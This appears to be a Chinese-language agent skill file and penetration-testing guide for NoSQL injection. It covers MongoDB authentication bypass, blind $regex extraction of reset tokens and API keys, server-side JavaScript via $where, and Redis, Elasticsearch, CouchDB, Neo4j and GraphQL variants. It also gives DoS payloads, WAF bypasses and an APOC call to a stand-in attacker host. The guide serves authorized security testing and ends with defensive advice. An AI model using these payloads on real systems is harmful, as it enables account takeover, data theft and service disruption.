---
name: nosql-injection
description: 利用应用程序传入用户输入与数据库引擎解析差异实现的 NoSQL 注入测试，覆盖 MongoDB 运算符注入、认证绕过、盲提取、GraphQL 变量注入及 Redis/DynamoDB/Elasticsearch/Neo4j 特定攻击面
---

# NoSQL 注入（NoSQL Injection）

NoSQL 注入利用应用程序向数据库查询传递用户输入的方式与数据库引擎解析该输入之间的差异。与 SQL 注入不同，NoSQL 注入通常涉及运算符注入（例如 MongoDB 的 `$gt`、`$regex`、`$where`）或结构注入（嵌入 JSON 子文档）。攻击面广泛：MongoDB 是主要目标，但 Redis、Elasticsearch、DynamoDB、Cassandra、CouchDB 和 Neo4j 各有不同的注入面。将变量直接传递到后端 NoSQL 过滤器的 GraphQL 解析器是常见的跨领域向量。

## 攻击面

**到达查询过滤器的输入形状**
- 直接解析为查询对象的 JSON 请求体参数
- 使用括号符号（`field[$ne]=`）的表单字段被 Express、PHP 和类似中间件强制转换为运算符对象
- URL 编码的 JSON 在查询字符串、请求头和 cookie 中
- 直接传递到解析器级别 NoSQL 过滤器的 GraphQL 变量

**允许注入的代码模式**
- 从用户输入直接传递给 `find`/`findOne`/`aggregate` 的原始过滤器字典/对象
- 字符串拼接到 Cypher / CQL / Redis 命令而非使用驱动参数化形式
- ODM 透传：Mongoose `{strict: false}`、Morphia 原始 `where()`、PyMongo `find()` 使用未净化的 JSON 字典（传统的 `eval()` 是致命的）
- 服务器端 JavaScript 面：`$where`、`$function`、`$accumulator`、CouchDB `_design` 视图

**涉及的数据存储**
MongoDB（主要）、Redis、Elasticsearch、DynamoDB、Cassandra、CouchDB、Neo4j。Couchbase / DocumentDB / HBase / ScyllaDB / Memcached 遵循相同的运算符注入或命令走私模式——DocumentDB 尤其可接受未修改的 MongoDB 载荷。

## 高价值目标

- 登录和认证端点（用户名/密码字段）
- 搜索和过滤 API（目录、用户搜索、管理员查询）
- 密码重置和令牌查找流程
- 按角色、计划或权限字段过滤的管理员查询
- 接受原始 JSON 对象作为查询参数的端点

## 信息收集

### Content-Type 和输入形状

- 识别接受 `application/json` 的端点——这些端点可以直接接收运算符对象
- 识别接受 `application/x-www-form-urlencoded` 的端点——括号符号 `username[$ne]=x` 在许多框架中映射为 `{username: {$ne: 'x'}}`（Express `body-parser`、PHP）
- 确定后端使用的是 Mongoose、原生 MongoDB 驱动还是 REST ODM 包装器

### 错误指纹识别

- 发送格式错误的 JSON：`{"username": {"$gt": ""}}`
- 在表单数据中发送括号符号：`username[$gt]=`
- 查找 MongoDB 错误消息：`MongoError`、`CastError`、`ValidationError`
- 揭示集合名称、字段名称、驱动版本的堆栈跟踪

### 运算符探测

测试运算符是否透传到数据库：
```json
{"username": {"$gt": ""}, "password": {"$gt": ""}}
```
如果认证成功或响应不同，则确认存在运算符注入。

## 关键漏洞

### MongoDB 认证绕过

针对 `db.users.findOne({username: input.username, password: input.password})` 形式的登录查询的经典运算符注入：

**JSON 请求体注入：**
```json
{"username": {"$ne": null}, "password": {"$ne": null}}
```
匹配两个字段都非空的第一个文档——通常是第一个用户/管理员。

**表单体（括号符号）：**
```
username[$ne]=invalid&password[$ne]=invalid
```

**变体：**
```json
{"username": "admin", "password": {"$gt": ""}}
{"username": {"$regex": ".*"}, "password": {"$gt": ""}}
{"username": {"$in": ["admin", "administrator", "root"]}, "password": {"$gt": ""}}
```

### 通过 `$regex` 的盲数据提取

当查询结果不直接反映但可观察时（布尔响应、重定向、时间），使用 `$regex` 逐字符提取字段值：
```json
{"username": "admin", "password": {"$regex": "^a"}}
{"username": "admin", "password": {"$regex": "^b"}}
...
```
对字符空间进行二分搜索以最小化请求次数。适用于任何字符串字段（令牌、重置码、API 密钥）。

### `$where` JavaScript 注入

如果 `$where` 运算符已启用（MongoDB 7.0+ 默认禁用；MongoDB 4.4–6.x 已弃用但将 `javascriptEnabled` 默认设为 `true`），注入任意服务器端 JavaScript：
```json
{"$where": "function(){return this.role == 'admin'}"}                          // 直接过滤——返回匹配文档
{"$where": "function(){return this.username == 'admin' && sleep(2000)}"}       // 仅时间预言——sleep() 返回 undefined（假值），因此不返回文档；观察延迟
```
`sleep()` 在较旧的 MongoDB 中可用于通过响应时间差异进行盲提取。

### `$function` 和 `$accumulator`（MongoDB 4.4+）

聚合中的服务器端 JavaScript。`$function` 必须位于表达式上下文中——`$expr`、`$project`、`$addFields` 等——而非顶级过滤器：
```json
{"$expr": {"$function": {"body": "function(doc){return doc.role == 'admin'}", "args": ["$$ROOT"], "lang": "js"}}}
```
受与 `$where` 相同的 `javascriptEnabled` 参数控制，但可通过聚合端点访问——当 `$where` 在查询层被过滤但聚合管道仍可受用户影响时非常有用。

### 聚合管道注入

`$match`、`$lookup` 和 `$project` 阶段接受与 `find()` 相同的运算符载荷。用户控制的 `$lookup.from` 是影响最大的变体——它可以将查询转向不同集合（例如从 `orders` 转向 `users`）并窃取跨租户数据。

### Redis 命令注入

当 Redis 命令通过字符串拼接构建时：
```python
redis.execute_command(f"SET {user_key} {value}")
```
注入换行字符（`\r\n`）以注入额外的 Redis 命令（RESP 协议注入）：
```
key\r\nSET backdoor attacker_controlled\r\nSET dummy
```

### Elasticsearch 查询字符串注入

`query_string` 和 `simple_query_string` 接受 Lucene 语法。用户输入直接流入：
```
q=normal+search            →   正常结果
q=*                        →   所有文档
q=role:admin               →   按字段过滤
q=_exists_:password_hash   →   存在性探测
```

对于通过 `_update` 的 Painless 脚本注入：
```json
{"script": {"source": "ctx._source.role = params.r", "params": {"r": "admin"}}}
```
如果 `source` 字段是用户控制的，可注入任意 Painless 代码。

### DynamoDB FilterExpression 注入

PartiQL 注入允许扩展预期查询：
```sql
-- 预期：
SELECT * FROM Users WHERE username = 'input'

-- 注入：
SELECT * FROM Users WHERE username = 'x' OR '1'='1
```

### Cassandra CQL 注入

CQL 是 SQL 形状的，因此当输入被拼接而非通过 `session.prepare()` 绑定时，注入遵循 SQL 模式：

```
username: ' OR '1'='1' ALLOW FILTERING --
username: 'x' OR token(username) > token('a') ALLOW FILTERING --
```

本地没有 `SLEEP` 或 OOB 原语——检测仅基于布尔/错误。

### CouchDB Mango 和视图注入

Mango 选择器在 `_find` 上接受与 MongoDB 相同形状的运算符载荷：
```json
POST /db/_find  { "selector": {"username": "admin", "password": {"$gt": ""}} }
POST /db/_find  { "selector": {"role": {"$regex": "^admin"}} }
```

`_design` 文档注入——如果用户输入流入设计文档的 `views.<name>.map`，JavaScript 在每次视图查询时在 Couch 沙箱中服务器端运行：
```json
{"views": {"x": {"map": "function(doc){ emit(doc._id, doc) }"}}}
```

另探测 `_all_docs?include_docs=true` 进行无范围枚举，并在进行载荷工作前检查 admin-party 配置错误（`_users/_all_docs` 无需认证即可访问）。

### Neo4j Cypher 注入

当用户输入被拼接到 Cypher 而非作为参数（`$param`）传递时：
```python
# 有漏洞
session.run(f"MATCH (u:User {{name: '{name}'}}) RETURN u")

# 注入：name = x'}) RETURN u UNION MATCH (u:User) RETURN u //
```

**APOC 滥用**（当通过 `dbms.security.procedures.unrestricted` 启用 `apoc.*` 过程时）：
- `CALL apoc.load.json('http://attacker/x')` — SSRF 和外部数据获取
- `CALL apoc.cypher.run("...", {})` — 从字符串动态执行查询
- `CALL dbms.security.listUsers()` — 在配置错误的 Community Edition 上枚举用户

### GraphQL 变量注入

将变量直接传递到后端 NoSQL 过滤器的解析器是常见的链式向量：
```graphql
query Login($input: UserFilter!) {
  user(filter: $input) { id role }
}
```
当 `$input` 到达 `db.users.findOne(input)` 时，发送：
```json
{"input": {"username": "admin", "password": {"$ne": ""}}}
```
使用内省（`__schema`、`__type`）枚举哪些输入类型接受任意对象——这些是运算符注入的候选。

### 服务器端 JavaScript 检测和 DoS

在投入 `$where` / `$function` 载荷前指纹 SSJS 状态：
```javascript
db.adminCommand({getParameter: 1, javascriptEnabled: 1})
```

DoS 面（仅在明确授权范围内使用）：
- **ReDoS**：`{"field": {"$regex": "^(a+)+$"}}` 对长值触发灾难性回溯
- **大型 `$in` 数组**：数千个值强制对无索引字段进行线性扫描
- **无限 `$where` 循环**：`{"$where": "while(true){}"}` 如果 SSJS 已启用且无查询超时
- **重型聚合**：跨大型无索引集合的链式 `$lookup`

## 绕过技术

**类型强制**
- 将运算符作为数组发送：`{"$gt": [""]}`——某些驱动强制转换数组
- 在同一请求中混合字符串和对象类型以触发解析器分支

**编码**
- URL 编码括号：`username%5B%24ne%5D=x` → `username[$ne]=x`
- 双重编码用于 JSON 解析后端前方的 WAF

**运算符替代方案**
- `$nin`（不在）、`$exists: false`、`$type`——当 `$ne` 被过滤时达到相同结果的替代运算符
- `$not` 包装另一个运算符：`{"field": {"$not": {"$eq": "value"}}}`
- `$expr` 结合 `$ne` 进行复杂比较：`{"$expr": {"$ne": ["$password", "wrong"]}}`

**结构操纵**
- 点键 vs 嵌套对象：`{"a.b": "c"}` vs `{"a": {"b": "c"}}`——净化器通常剥离一种形式但放行另一种
- 数组 vs 对象运算符包装：某些解析器将 `["$or", ...]` 视为运算符数组
- 原型污染：JSON 请求体中的 `__proto__` 和 `constructor.prototype` 键污染被下游查询构建器消费的 Object 原型
- `$regex` 不区分大小写标志（`"$options": "i"`）扩宽了大小写敏感过滤器遗漏的匹配

## 测试方法论

1. **识别接收查询的端点**——登录、搜索、过滤、查找
2. **确定输入格式**——JSON 请求体 vs 表单字段 vs URL 参数
3. **发送错误探测载荷**——畸形的运算符对象；观察 MongoDB/驱动错误
4. **尝试运算符注入**——针对登录端点使用 `$ne`、`$gt`、`$regex`
5. **确认布尔预言**——真/假谓词之间的响应、状态、重定向不同
6. **盲数据提取**——对敏感字段（令牌、重置码）逐字符 `$regex`
7. **测试 `$where`**——如果检测到较旧 MongoDB 版本，尝试基于 JavaScript sleep 的时间检测
8. **探测聚合端点**——将运算符注入 `filter`/`match`/`sort` 字段
9. **测试非 MongoDB 存储**——Elasticsearch `query_string`、Redis 命令构建、DynamoDB PartiQL、CouchDB Mango 选择器、Neo4j Cypher 拼接、Cassandra CQL
10. **测试 GraphQL 解析器**——通过变量在任何到达 NoSQL 过滤器的输入类型上提交运算符对象；使用 `__schema` 内省枚举候选

## 验证

1. 演示认证绕过：发送运算符载荷，确认登录对任意/第一个账户成功
2. 通过 `$regex` 盲提取提取可验证的密钥（密码哈希、重置令牌、API 密钥）
3. 展示至少两个不同的运算符载荷有效以排除巧合
4. 提供前后对比：正常请求返回 401，注入请求返回 200
5. 对于 `$where`：展示使用和不使用 `sleep()` 的时间差异

## 误报判定

- 框架级查询构建器在构建查询前将输入强制转换为字符串（Mongoose `strict` 模式启用）
- 在运算符键到达驱动前将其剥离的输入净化
- 接受 JSON 但将 `password` 字段强制转换为字符串的端点——运算符对象变为 `[object Object]`
- 由验证错误而非实际运算符执行引起的响应差异

## 影响

- 认证绕过授予对任意或所有账户的访问
- 通过盲 regex 枚举完全提取敏感字段（令牌、哈希密码、PII）
- 通过直接查询管理员/超级用户记录实现权限提升
- 通过放大的 `$ne`/`$regex`/`$gt` 过滤器大规模窃取数据
- 在未修补的 MongoDB 实例上通过 `$where` 执行服务器端 JavaScript

## 专家技巧

1. 始终尝试 JSON 请求体（`{"field": {"$ne": null}}`）和括号符号表单（`field[$ne]=`）——不同中间件处理方式不同
2. 针对重置令牌和 API 密钥字段使用 `$regex` 提取，不仅限于密码
3. 通过错误消息或 `/admin/serverStatus` 检查 MongoDB 版本；`$where` 在 pre-7.0 实例上默认激活——包括 4.4–6.x 目标，其中 `javascriptEnabled` 已弃用但尚未禁用，除非显式加固
4. 对于 Elasticsearch，在尝试脚本注入前先尝试 `_cat/indices`、`_mapping` 和 `_search` 配合 `query_string: *`
5. 将认证绕过与对 `/admin` 或 `/api/users` 的第二个请求结合以扩大影响
6. 使用二分搜索自动化 `$regex` 提取：每字符 7 次请求 vs 线性搜索的 94 次
7. GraphQL 解析器是一个尚未充分探索的入口点——在任何到达 NoSQL 过滤器的输入类型中尝试运算符对象，并使用内省查找候选字段

## 总结

NoSQL 注入利用与 SQL 注入相同的根因——用户输入控制查询结构——但通过运算符嵌入而非语法破坏。MongoDB 是主要目标；强制执行模式验证、使用参数化等效方案（严格模式、类型化模式），且绝不将原始用户输入作为查询对象传递。